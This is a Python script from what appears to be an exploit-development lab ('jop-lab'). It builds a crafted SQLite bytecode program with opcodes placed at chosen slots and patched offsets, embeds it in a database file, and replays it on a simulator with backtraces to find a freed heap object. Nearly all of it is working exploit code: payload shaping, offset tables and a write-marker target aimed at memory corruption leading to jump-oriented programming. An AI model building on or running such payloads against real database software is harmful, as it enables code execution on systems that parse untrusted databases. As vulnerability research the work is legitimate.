#!/usr/bin/env python3
"""exp_v3ff.py - jop-lab v3 shaped payload replayed on sim_ff with backtraces
to NAME the 56-byte object that was the first free after arm in v3."""
import os, subprocess, sys
import common, gen_ff
import gen_dyn_fce5
from mkprog import op, check_framing
import mkprog

def shaped_payload3():
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('OpenRead', p1=0, p2=27, p3=2, p4type=-3, p4=6))   # slot 8
    ops.append(op('NotExists', p1=0, p2=17, p3=1))                  # slot 9
    ops.append(op('Column', p1=0, p2=2, p3=1))                      # slot 10
    ops.append(op('SetCookie', p1=2, p2=301, p3=0))                 # slot 11 (dyn)
    ops.append(op('SetCookie', p1=2, p2=0, p3=0))                   # slot 12 (dyn)
    ops.append(op('ResultRow', p1=1, p2=0))                         # slot 13
    ops += [op('Noop') for _ in range(3)]                           # 14..16
    ops.append(op('Halt'))                                          # slot 17
    return mkprog.make_payload(ops)

tag = sys.argv[1] if len(sys.argv) > 1 else 'v3ff'
pay = shaped_payload3()
ok, est, out = check_framing(pay)
print('framing', ok, est, len(out))
gen_dyn_fce5.P3_OFFS = [11 * 40 + 12, 12 * 40 + 12]
gen_dyn_fce5.PROG_SLOT = 8
src = os.path.join(common.WORK, 'src_%s.db' % tag)
db = os.path.join(common.WORK, '%s.db' % tag)
outdb = os.path.join(common.WORK, 'o%s.db' % tag)
common.gen_pw.build(src, pay, 42, 1016, None)
gen_dyn_fce5.build(src, db, mode='dyn', nrow=2, target=0x40, marker=0x1234ABCD, kind='write')
env = dict(os.environ, NB_JOP_ARM='1', NB_JOP_CALL='0', NB_JOP_TRACE='1', NB_JOP_MAX='4',
           NB_JOP_BT='1', NB_SETCOOKIE='1', NB_FTSTAB='1', NB_JOP_MEMTRACE='1')
p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=120)
open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
print('exit', p.returncode)
lines = p.stderr.splitlines()
outl = []
for i, l in enumerate(lines):
    if l.startswith('NBJOP_ARMED'):
        outl = lines[i:i + 80]
        break
for l in outl[:70]:
    print(' ', l[:250])
